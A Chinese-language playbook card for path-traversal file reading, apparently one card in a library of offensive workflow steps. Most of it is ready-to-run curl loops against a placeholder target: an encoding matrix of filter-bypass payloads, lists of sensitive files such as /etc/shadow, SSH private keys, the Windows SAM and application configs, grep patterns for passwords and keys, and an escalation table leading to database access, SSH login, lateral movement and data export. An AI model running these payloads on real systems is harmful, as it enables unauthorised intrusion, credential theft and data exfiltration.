---
name: path-traversal-read
aliases: ["下载参数带路径读文件", "报错栈里全是绝对路径", "导出接口fileName能改吗", "读到了不确定是不是真文件"]
description: >-
  参数里出现 file / path / filename / download / src / template / lang 且值像路径时用。触发：
  `?file=a.txt`、`?download=/data/2024/report.pdf`、`?path=upload/`、导出接口带 `fileName`、报错栈里带
  绝对路径（`/www/wwwroot/`、`D:\wwwroot\`）。产出：一份**已读到并认出内容**的文件清单（路径 + 判真依据 +
  敏感字段），或"过滤到位"的结论（附被拦证据）。
group: file
chain_stage: ② 互联网资产权限·文件读取
absorbed:
  - path-traversal-lfi / path-traversal-pentest
  - php-file-read-audit / nginx-alias-traversal（alias 段并入本卡 §3.6）
version: 1.0.0
---
# 任意文件读取（穿越 / 下载 / 模板参数）

## 一、触发信号
- 参数名命中：`file` `path` `filename` `name` `download` `src` `url` `template` `tpl` `lang` `theme` `img` `attach` `log`。
- 值像路径：`?file=/data/2024/report.pdf`、`?path=upload/2026/05/`、`?download=..%2F..%2Fetc%2Fpasswd`。
- 下载接口带 `Content-Disposition` 和真实文件名，但文件名由参数拼出（`?n=../../../../etc/passwd`）。
- 报错栈/前端资源路径透出绝对目录，可直接反推层数（`/www/wwwroot/app/uploads/`、`D:\wwwroot\`）。
- 导出/备份/日志查看/字体/语言包/模板预览类接口——最容易把路径直接传进 `readfile`/`FileInputStream`。

## 二、判据

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `read-confirmed` | 回包出现**只有该系统才有的内容**且格式对得上：`/etc/passwd` 的 `root:x:0:0:`、`web.xml` 的 `<web-app`、`application.yml` 的 `spring:`、`.env` 的 `DB_PASSWORD=`；同时满足"改读另一文件内容随之变化" | 路径 + 命中特征串 + 前 200 字节 + 原始请求 |
| `read-unverified` | 200 且**长度随路径变化**（穿越成立），但内容读不出（base64/压缩/加密/只回摘要），或只能读公开静态文件 | 只记"能穿不能读"，附长度差分表 |
| `read-hint` | 状态码或字节数随 payload 变动（真实文件 200、不存在 500），或报错回显绝对路径；无任何内容回显 | 记两组变化前后对比 + 报错原文 |
| `false-positive` | 回的是 SPA 的 `index.html`（任意路径 body hash 与 `/` 一致）、模板「文件不存在」页、WAF 拦截页；或 `root:x:` 来自本地伪造的 HTML | 写清 body hash 相同这条证据 |

硬门槛：`read-confirmed` 必须有两个不同文件的**内容对照**（例如 `/etc/passwd` 与 `/etc/hostname` 各取一份）；只有一个文件回 200 一律按 `read-unverified` 记。

## 三、命令
### 3.1 基线差分（先证"参数真的影响内容"）
```bash
for u in "/" "?file=AAAA" "?file=/etc/hostname" "?file=/etc/nonexist_$RANDOM"; do
  printf '%-34s ' "$u"
  curl -sk -o /tmp/b -w '%{http_code} %{size_download} ' "<TARGET>/$u"; md5sum /tmp/b | cut -c1-12
done
```
任意路径 body hash 与 `/` 完全一致 = 该参数没进文件系统（或全被路由兜底），到此为止。

### 3.2 编码矩阵（按过滤强度升级，一轮全跑）
```bash
for e in \
  "../../../../etc/passwd" "/etc/passwd" \
  "..%2f..%2f..%2f..%2fetc%2fpasswd" \
  "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" \
  "..%252f..%252f..%252f..%252fetc%252fpasswd" \
  "..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd" \
  "..%e0%80%af..%e0%80%af..%e0%80%af..%e0%80%afetc%e0%80%afpasswd" \
  "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd" \
  "....//....//....//....//etc/passwd" "....\/....\/....\/....\/etc/passwd" \
  "..%5c..%5c..%5c..%5cwindows%5cwin.ini" \
  "..%2f..%2f..%2f..%2fetc%2fpasswd%00.jpg" \
  "..%2f..%2f..%2f..%2fetc/./passwd/./././././" \
  "..%c0%af..%c0%af..%c0%af..%c0%afproc%c0%afself%c0%afenviron" ; do
  out=$(curl -sk --path-as-is "<TARGET>/?file=$e")
  case "$out" in *"root:x:0:0:"*|*"[extensions]"*|*"HTTP_USER_AGENT"*) echo "HIT  $e";; esac
done
```
| 变体 | 绕过什么 | 关键点 |
|---|---|---|
| `/etc/passwd` | 什么都不绕 | **先试绝对路径**，省去猜层数 |
| `%2e%2e%2f` | 明文 `../` 过滤 | 服务端 urldecode 一次 |
| `%252f` | 过滤在 decode 之前 | 解两次才还原 |
| `..%c0%af` | 字节级 ASCII 过滤 | UTF-8 overlong `/`，老 Tomcat/Java 命中 |
| `..%ef%bc%8f` | `..` + 全角斜线过滤 | 全角 `／`(U+FF0F) |
| `....//` | 只删一轮 `../` | 删完拼回 `../` |
| `..%5c` | 只过滤正斜线 | Windows 反斜线 |
| `%00` | 后缀白名单 | PHP < 5.3.4 截断 |

⚠️ 必带 `--path-as-is`：curl 默认把 URL 里的 `../` 折叠掉，请求实际变成 `/etc/passwd`，这是本卡第一号假阴性。query 里的 `%` 别再交给 `--data-urlencode` 二次编码。

### 3.3 Linux 目标清单（一遍批量取，按字节数看谁存在）
```bash
for f in /etc/passwd /etc/shadow /etc/hosts /etc/hostname /etc/resolv.conf /etc/os-release \
  /proc/self/environ /proc/self/cmdline /proc/self/status /proc/self/mountinfo /proc/net/tcp \
  /var/www/html/.env /var/www/html/config.php /var/www/html/wp-config.php /var/www/html/.git/config \
  /etc/nginx/nginx.conf /usr/local/nginx/conf/nginx.conf /etc/nginx/conf.d/default.conf \
  /etc/apache2/apache2.conf /etc/httpd/conf/httpd.conf \
  /root/.ssh/id_rsa /root/.bash_history /root/.my.cnf /etc/my.cnf /etc/redis.conf \
  /var/spool/cron/root /etc/crontab /root/.docker/config.json ; do
  n=$(curl -sk --path-as-is -o /tmp/f -w '%{http_code} %{size_download}' "<TARGET>/?file=$f")
  printf '%-40s %s :: ' "$f" "$n"; head -c 70 /tmp/f | tr -d '\0' | tr '\n' ' '; echo
done
```

### 3.4 Windows 目标清单
```bash
for f in 'C:/Windows/win.ini' 'C:/Windows/System32/drivers/etc/hosts' \
  'C:/inetpub/wwwroot/web.config' 'C:/Windows/System32/inetsrv/config/applicationHost.config' \
  'C:/Windows/System32/config/SAM' 'C:/Users/Administrator/.ssh/id_rsa' \
  'C:/xampp/apache/conf/httpd.conf' 'C:/Windows/System32/license.rtf' ; do
  curl -sk --path-as-is "<TARGET>/?file=$f" -o /tmp/w; echo "== $f $(wc -c </tmp/w)"; head -c 70 /tmp/w
done
```
路径分隔符全用 `/` 在 Windows 上同样成立；`..\` 与 `%5c` 在只过滤 `/` 时可用。

### 3.5 Java 侧：WEB-INF 与 classes（判"真穿越"最强的证据）
`WEB-INF`、`classes` 走 servlet 路由**永远 404/403**，能被读到只可能是文件系统读原语——命中即等于拿到源码与配置。

```bash
APP=/usr/local/tomcat/webapps/ROOT     # 换 /opt/tomcat/webapps/app、/data/app，或从报错栈反推
for f in WEB-INF/web.xml WEB-INF/classes/application.properties WEB-INF/classes/application.yml \
  WEB-INF/classes/application-prod.yml WEB-INF/classes/jdbc.properties WEB-INF/classes/db.properties \
  WEB-INF/classes/config/application.yml WEB-INF/classes/log4j2.xml WEB-INF/classes/logback.xml \
  WEB-INF/classes/generatorConfig.xml WEB-INF/classes/mapper/UserMapper.xml \
  META-INF/context.xml META-INF/maven/*/pom.properties ; do
  curl -sk --path-as-is -o /tmp/j "<TARGET>/?file=$APP/$f"
  echo "== $f  $(wc -c </tmp/j)B"; grep -aoiE 'password|passwd|jdbc:|secret|accessKey|access-key|privateKey|datasource|url=' /tmp/j | sort -u | head
done
```
优先看四个：`META-INF/context.xml`（Tomcat 数据源明文口令）、`WEB-INF/classes/application-*.yml`（DB/Redis/Nacos/OSS 四件套）、`web.xml`（`<servlet-class>` 给出框架与版本）、`pom.properties`（精确版本 → 直接查 Nday）。

### 3.6 其它穿越面（同一条原语的不同入口）
```bash
curl -sk --path-as-is "<TARGET>/download?n=../../../../etc/passwd"          # 下载类
curl -sk --path-as-is "<TARGET>/api/file?path=..%2f..%2f..%2fetc%2fpasswd" # JSON/参数类
curl -sk --path-as-is "<TARGET>/static../conf/nginx.conf"                  # nginx alias 不匹配
curl -sk --path-as-is "<TARGET>/img/..%2f..%2f..%2fetc%2fpasswd"           # alias 后半段
```
alias 命中的前提：`location /static { alias /home/www/static/; }` 且 location 与 alias 结尾斜线不一致，`/static../` 被拼成 `/home/www/static/../`。

### 3.7 读到的内容转成资产（只取字段，不搬整份配置）
```bash
curl -sk --path-as-is "<TARGET>/?file=/var/www/html/.env" | grep -aiE 'host|user|pass|key|secret|token|bucket|oss'
curl -sk --path-as-is "<TARGET>/?file=/proc/net/tcp" | python3 -c '
import sys
for l in sys.stdin.read().splitlines()[1:]:
    f=l.split()
    if len(f)<4: continue
    ip=lambda s:".".join(str(x) for x in bytes.fromhex(s)[::-1])
    a,b=f[1].split(":"),f[2].split(":")
    print(ip(a[0])+":"+str(int(a[1],16)),"->",ip(b[0])+":"+str(int(b[1],16)),"st="+f[3])
' | sort -u | head -30
```
`/proc/net/tcp` 的地址是十六进制小端，上面直接解成点分十进制；`st=0A` 是 LISTEN。解出来的 `10.x`/`172.x` 目标直接进资产库——这是从只读原语里拿横向面的最短路径。

## 四、升级路径
| 读到什么 | 下一步 | 交给谁 |
|---|---|---|
| `.env` / 配置里的 DB、Redis 口令 | 直连取数（先 `nc -z` 确认可达） | `unauth-exploit`、`owned-database` |
| `id_rsa` 明文私钥 | 试 SSH（先确认该私钥对应用户与网段） | `credential-attack` |
| `application.yml` 里的内网地址、Nacos、OSS AK | 横向 + 对象存储 | `lateral-movement`、`object-storage-unauth` |
| `context.xml` / `jdbc.properties` 的库口令 | 直连数据库导出 | `exfil`、`data-quality-verify` |
| 只读得到源码、读不到可写点 | 换 primitives：写盘 / 上传 | `arbitrary-write-to-rce`、`upload-getshell` |
| 能读但要执行代码 | 让读取变成包含 | `lfi-rfi-deep` |

## 五、常见假阴性
1. **没加 `--path-as-is`**：curl 把 `../` 折叠成干净路径，请求根本不含穿越串，必然"没有漏洞"。
2. **只测 `/etc/passwd` 就判黑名单**：目标可能在 distroless 容器里没有该文件，或 `open_basedir` 只放开 web 根。改测相对路径 `./index.php`、`../index.php`、同目录已知文件，先证"能不能读同级"。
3. **Windows 目标用 `../` 打不通**：多数只过滤 `/`，`..\`、`..%5c` 才通；顺带试 `x.php::$DATA` 读法。
4. **200 且长度不同就报洞**：模板「文件不存在」页也随文件名变长度。必须比 body hash：真实文件与随机文件哈希要不同，且同一文件两次必须相同。
5. **参数在 query 且网关做过一次 decode**：单编码被吃掉，换 `%252e%252e%252f`；反过来，`--path-as-is` 对 query 无意义，别在 query 上等它生效。

## 六、清理与留痕
- 只读不写：不留任何文件到目标；探测用的随机路径（`/etc/nonexist_$RANDOM`）本身不落盘。
- 每条命中记四样：完整 payload（含编码形态）、HTTP 状态、字节数、命中特征串前 200 字节。
- 读到的口令只入库（`credential_add` 明文 + `runs/` 证据），不整份配置贴进报告。

## 七、与相邻卡的分工
本卡是**读**：路径穿越、下载参数、模板/语言参数的文件读取。执行侧的包含（`php://filter` 链、日志投毒、session 投毒、pearcmd、`/proc/self/*` 执行、Nginx alias RCE）= `lfi-rfi-deep`（alias 的文件读取部分留本卡 §3.6）；上传点的后缀与解析 = `upload-getshell`；写盘 = `arbitrary-write-to-rce`；桶直连 = `object-storage-unauth`。
